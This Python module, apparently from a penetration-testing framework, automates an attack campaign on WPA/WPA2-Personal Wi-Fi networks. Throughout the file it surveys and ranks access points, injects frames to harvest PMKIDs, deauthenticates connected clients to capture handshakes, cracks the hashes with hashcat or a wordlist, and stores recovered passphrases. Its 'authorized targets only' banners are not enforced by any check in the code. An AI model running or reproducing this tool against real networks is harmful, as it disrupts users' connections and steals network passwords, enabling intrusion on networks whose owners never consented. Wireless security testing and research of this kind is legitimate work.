#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Wifite-style automated WPA lab campaign: survey → PMKID / handshake → crack → vault.

Authorized targets only. Requires Linux monitor mode + injection.
"""

from __future__ import annotations

import json
import os
import platform
import time
from pathlib import Path
from typing import Any, Dict, List

from kittysploit import *
from lib.protocols.wlan.hashcat_backend import crack_hc22000, hashcat_available
from lib.protocols.wlan.models import AccessPointRecord
from lib.protocols.wlan.wlan_client import Wlan_client


class Module(Auxiliary, Wlan_client):
    __info__ = {
        "name": "WiFi Wifite-Style Campaign",
        "description": (
            "Automated WPA PSK campaign: multi-channel survey, rank by RSSI, then per-AP "
            "PMKID harvest, handshake capture (+ optional deauth), crack (hashcat or CPU), "
            "and WLAN vault — authorized lab targets only."
        ),
        "author": ["KittySploit Team"],
        "tags": ["wlan", "wifi", "wifite", "campaign", "automation", "hc22000"],
        "references": ["https://attack.mitre.org/techniques/T1110.002/"],
        "attack": {
            "prerequisites": [
                "Linux, monitor mode, injection-capable NIC",
                "Written authorization for every SSID/BSSID in scope",
            ],
        },
        "agent": {
            "risk": "intrusive",
            "approval_required": True,
        },
    }

    survey_timeout = OptInteger(50, "Recon scan duration (seconds)", required=False)
    max_targets = OptInteger(5, "Max APs to attack this run (0 = all in scope)", required=False)
    min_rssi = OptInteger(-75, "Ignore APs weaker than this RSSI (dBm)", required=False)
    wpa_psk_only = OptBool(True, "Only WPA/WPA2-Personal (skip open/enterprise)", required=False)
    attack_pmkid = OptBool(True, "Try PMKID harvest before handshake", required=False)
    attack_handshake = OptBool(True, "Capture 4-way handshake if PMKID fails", required=False)
    attack_wps_pixie = OptBool(False, "Run WPS Pixie-Dust probe when WPS is advertised", required=False)
    deauth_first = OptBool(True, "Deauth one client before handshake capture", required=False)
    channel_hop = OptBool(True, "Hop channels during survey (Linux)", required=False)
    five_ghz = OptBool(True, "Include 5 GHz in survey", required=False)
    bssid_filter = OptString("", "Comma-separated BSSIDs to include (empty = all)", required=False)
    wordlist = OptFile("", "Wordlist for crack (skip store-only if empty)", required=False)
    use_hashcat = OptBool(True, "Prefer hashcat when installed", required=False)
    max_passwords = OptInteger(250000, "CPU crack budget when hashcat unavailable", required=False)
    handshake_time = OptInteger(75, "Handshake sniff seconds per AP", required=False)
    output_dir = OptString("", "Campaign output dir (default output/wlan_campaigns/...)", required=False)

    def check(self):
        if platform.system().lower().startswith("win"):
            print_error("Wifite campaign requires Linux monitor mode (not supported on Windows netsh).")
            return False
        return self.wlan_check_iface()

    def _campaign_dir(self) -> Path:
        raw = str(self.output_dir or "").strip()
        if raw:
            path = Path(raw)
        else:
            stamp = time.strftime("%Y%m%d_%H%M%S")
            root = Path(os.getcwd())
            for parent in [root, *root.parents]:
                if (parent / "output").is_dir() or (parent / "kittyconsole.py").is_file():
                    root = parent
                    break
            path = root / "output" / "wlan_campaigns" / stamp
        path.mkdir(parents=True, exist_ok=True)
        return path

    def _filter_set(self) -> set[str]:
        raw = str(self.bssid_filter or "").strip()
        if not raw:
            return set()
        return {p.strip().lower() for p in raw.split(",") if p.strip()}

    def _eligible(self, ap: AccessPointRecord) -> bool:
        filt = self._filter_set()
        if filt and ap.bssid.lower() not in filt:
            return False
        if ap.rssi is not None and ap.rssi < int(self.min_rssi or -75):
            return False
        enc = (ap.encryption or "").lower()
        if bool(self.wpa_psk_only):
            if "open" in enc or "enterprise" in enc or "802.1x" in enc:
                return False
            if "wpa" not in enc and "psk" not in enc and "personal" not in enc:
                if enc not in ("unknown", ""):
                    return False
        return True

    def _survey(self, timeout: float) -> Dict[str, AccessPointRecord]:
        channel_list = self.wlan_default_channels(bool(self.five_ghz))
        state = self.wlan_reset_scan_state()

        def on_frame(raw: bytes, rssi: int | None) -> None:
            beacon = self.wlan_parse_beacon(raw, rssi=rssi)
            if not beacon:
                return
            rec = self.wlan_register_beacon(beacon)
            if rssi is not None:
                rec.rssi = rssi

        hop = bool(self.channel_hop) and platform.system() == "Linux"
        print_info(f"Campaign survey on {self.iface} ({timeout:.0f}s)")
        if len(channel_list) <= 1 or not hop:
            self.wlan_sniff(on_frame, timeout=float(timeout))
        else:
            dwell = max(1.0, min(4.0, timeout / max(1, len(channel_list))))
            self.wlan_sniff_channels(on_frame, self.wlan_scan_hop_order(channel_list), dwell=dwell, hop=True)
        return dict(state.aps)

    def _attack_pmkid(self, ap: AccessPointRecord, out: Path) -> str:
        bssid = ap.bssid.lower()
        ssid = ap.ssid if ap.ssid != "<hidden>" else ""
        if not ssid:
            print_warning(f"  PMKID skip {bssid} — hidden SSID")
            return ""
        ch = int(ap.channel or 0)
        if ch:
            self.wlan_set_channel(ch)
        station = self.wlan_pmkid_sta_mac()
        rsn_ie = b""
        ssid_map = {bssid: ssid}
        self.wlan_reset_handshake_tracker()
        frames: list[bytes] = []

        def learn_rsn(raw: bytes, _rssi: int | None) -> None:
            nonlocal rsn_ie
            beacon = self.wlan_parse_beacon(raw)
            if beacon and beacon.bssid.lower() == bssid and beacon.ies:
                rsn_ie = self.wlan_rsn_from_beacon_ies(beacon.ies)

        self.wlan_sniff(learn_rsn, timeout=3.0)

        def on_eapol(raw: bytes) -> None:
            frames.append(raw)
            eap = self.wlan_parse_eapol(raw)
            if eap:
                self.wlan_track_parsed_eapol(eap, ssid_map)

        for attempt in range(2):
            print_status(f"  PMKID round {attempt + 1}/2")
            auth = self.wlan_build_open_auth(bssid, station)
            assoc = self.wlan_build_assoc(bssid, station, ssid, rsn_ie)
            self.wlan_inject_raw([auth, assoc], count=2)
            time.sleep(0.35)
            self.wlan_sniff(lambda raw, r: on_eapol(raw), timeout=12.0)

        lines = self.wlan_export_hc22000(ssid_map)
        tag = bssid.replace(":", "")
        hc = out / f"pmkid_{tag}.hc22000"
        if lines:
            self.wlan_write_hc22000(str(hc), lines)
            print_success(f"  PMKID hash → {hc.name}")
            return str(hc)
        if frames:
            pcap = out / f"pmkid_{tag}.pcap"
            self.wlan_write_pcap(str(pcap), frames)
            print_warning(f"  PMKID incomplete — {pcap.name}")
        return ""

    def _pick_client(self, ap: AccessPointRecord, state_clients: List[str]) -> str:
        for mac in state_clients:
            if mac in ap.clients:
                return mac
        if ap.clients:
            return next(iter(ap.clients))
        return ""

    def _attack_handshake(self, ap: AccessPointRecord, out: Path, client: str) -> str:
        bssid = ap.bssid.lower()
        ssid = ap.ssid if ap.ssid != "<hidden>" else ""
        if not ssid:
            return ""
        ch = int(ap.channel or 0)
        if ch:
            self.wlan_set_channel(ch)
        cap_t = max(20, int(self.handshake_time or 75))
        ssid_map = {bssid: ssid}
        self.wlan_reset_handshake_tracker()
        frames: list[bytes] = []

        if client and bool(self.deauth_first):
            print_status(f"  Deauth client {client}")
            try:
                for fr in self.wlan_build_client_deauth(bssid, client):
                    self.wlan_inject_raw([fr], count=4)
            except (PermissionError, OSError) as exc:
                print_warning(f"  Deauth: {exc}")
            time.sleep(0.4)

        def on_frame(raw: bytes, _rssi: int | None) -> None:
            beacon = self.wlan_parse_beacon(raw)
            if beacon and beacon.ssid:
                self.wlan_note_beacon_ssid(beacon, ssid_map)
            eap = self.wlan_parse_eapol(raw)
            if not eap or eap.bssid.lower() != bssid:
                return
            if client and eap.station.lower() != client:
                return
            frames.append(raw)
            self.wlan_track_parsed_eapol(eap, ssid_map)
            print_status(f"  EAPOL M{eap.key_message} ← {eap.station}")

        print_status(f"  Handshake capture {cap_t}s...")
        self.wlan_sniff(on_frame, timeout=float(cap_t))
        lines = self.wlan_export_hc22000(ssid_map)
        tag = bssid.replace(":", "")
        hc = out / f"hs_{tag}.hc22000"
        if lines:
            self.wlan_write_hc22000(str(hc), lines)
            if frames:
                self.wlan_write_pcap(str(out / f"hs_{tag}.pcap"), frames)
            print_success(f"  Handshake hash → {hc.name}")
            return str(hc)
        return ""

    def _attack_wps(self, ap: AccessPointRecord) -> bool:
        if not ap.wps:
            return False
        bssid = ap.bssid.lower()
        ssid = ap.ssid if ap.ssid != "<hidden>" else ""
        if not ssid:
            return False
        print_status(f"  WPS Pixie probe on {ssid}")
        ch = int(ap.channel or 0)
        if ch:
            self.wlan_set_channel(ch)
        sta = self.wlan_pmkid_sta_mac()
        wps = None

        def on_beacon(raw: bytes, _rssi: int | None) -> None:
            nonlocal wps
            beacon = self.wlan_parse_beacon(raw)
            if beacon and beacon.bssid.lower() == bssid:
                wps = beacon.wps if hasattr(beacon, "wps") else None

        self.wlan_sniff(on_beacon, timeout=8.0)
        if wps is None:
            print_warning("  WPS not confirmed on air — skipping pixie")
            return False
        print_info("  Run auxiliary/wlan/wps_pixie for full Pixie-Dust on this BSSID")
        return False

    def _crack(self, hc_path: str, ssid: str, bssid: str) -> str:
        wl = str(self.wordlist or "").strip()
        if not wl or not Path(wl).is_file():
            print_info("  No WORDLIST — hash stored only")
            return ""
        if bool(self.use_hashcat) and hashcat_available():
            print_status("  hashcat -m 22000...")
            found, msg = crack_hc22000(hc_path, wl, timeout=1200.0)
            if found.get("password"):
                print_success(f"  hashcat PSK: {found['password']}")
                return found["password"]
            if msg and msg != "no match":
                print_warning(f"  hashcat: {msg}")
        passwords = list(self.wlan_iter_wordlist(wl))
        passwords.extend(self.wlan_ssid_wordlist_variants(ssid))
        passwords = self.wlan_merge_wordlists(passwords)
        limit = int(self.max_passwords or 0)
        if limit > 0:
            passwords = passwords[:limit]
        print_status(f"  CPU crack ({len(passwords)} passwords)...")
        found = self.wlan_crack_hashes(hc_path, passwords)
        if not found:
            return ""
        pwd = next(iter(found.values()))
        print_success(f"  CPU PSK: {pwd}")
        return pwd

    def run(self):
        camp = self._campaign_dir()
        print_info("=" * 78)
        print_info(f"Wifite-style campaign → {camp}")
        print_warning("Authorized targets only — verify scope before continuing.")
        print_info("=" * 78)

        try:
            aps = self._survey(float(max(10, int(self.survey_timeout or 50))))
        except (PermissionError, OSError) as exc:
            print_error(str(exc))
            return False

        ranked: List[AccessPointRecord] = []
        for rec in aps.values():
            if self._eligible(rec):
                ranked.append(rec)
        ranked.sort(key=lambda r: (r.rssi if r.rssi is not None else -999), reverse=True)
        cap = int(self.max_targets or 0)
        if cap > 0:
            ranked = ranked[:cap]

        if not ranked:
            print_warning("No eligible APs after filters")
            return False

        print_info(f"Attack queue: {len(ranked)} AP(s)")
        for i, ap in enumerate(ranked, 1):
            label = ap.ssid if ap.ssid != "<hidden>" else "<hidden>"
            print_status(
                f"[{i}/{len(ranked)}] {label} {ap.bssid} CH{ap.channel or '?'} "
                f"{ap.rssi or '?'} dBm {ap.encryption}"
            )

        report: Dict[str, Any] = {
            "started": time.time(),
            "iface": self.iface,
            "targets": [],
        }
        for ap in ranked:
            tag = ap.bssid.replace(":", "")
            sub = camp / tag
            sub.mkdir(parents=True, exist_ok=True)
            entry: Dict[str, Any] = {
                "bssid": ap.bssid,
                "ssid": ap.ssid,
                "channel": ap.channel,
                "rssi": ap.rssi,
                "encryption": ap.encryption,
                "wps": ap.wps,
                "cracked": False,
            }
            hc_path = ""

            if bool(self.attack_pmkid):
                try:
                    hc_path = self._attack_pmkid(ap, sub)
                except (PermissionError, OSError) as exc:
                    print_warning(f"  PMKID failed: {exc}")

            if not hc_path and bool(self.attack_handshake):
                client = self._pick_client(ap, list(ap.clients))
                try:
                    hc_path = self._attack_handshake(ap, sub, client)
                except (PermissionError, OSError) as exc:
                    print_warning(f"  Handshake failed: {exc}")

            if not hc_path and bool(self.attack_wps_pixie):
                self._attack_wps(ap)

            if hc_path:
                ssid = ap.ssid if ap.ssid != "<hidden>" else ""
                pwd = self._crack(hc_path, ssid, ap.bssid)
                if pwd:
                    entry["cracked"] = True
                    entry["psk"] = pwd
                    self.wlan_vault_store(
                        ssid=ssid,
                        bssid=ap.bssid,
                        secret_type="psk",
                        secret=pwd,
                        hash_file=hc_path,
                        nickname=f"wifite-{ssid}"[:48],
                    )
                else:
                    self.wlan_vault_store(
                        ssid=ssid,
                        bssid=ap.bssid,
                        secret_type="hash_ref",
                        hash_file=hc_path,
                        nickname=f"wifite-{ssid}"[:48],
                    )
            report["targets"].append(entry)

        report["finished"] = time.time()
        summary = camp / "campaign.json"
        summary.write_text(json.dumps(report, indent=2), encoding="utf-8")
        cracked = sum(1 for t in report["targets"] if t.get("cracked"))
        print_info("=" * 78)
        print_success(f"Campaign done — {cracked}/{len(report['targets'])} PSK recovered")
        print_success(f"Report → {summary}")
        return cracked > 0 or len(report["targets"]) > 0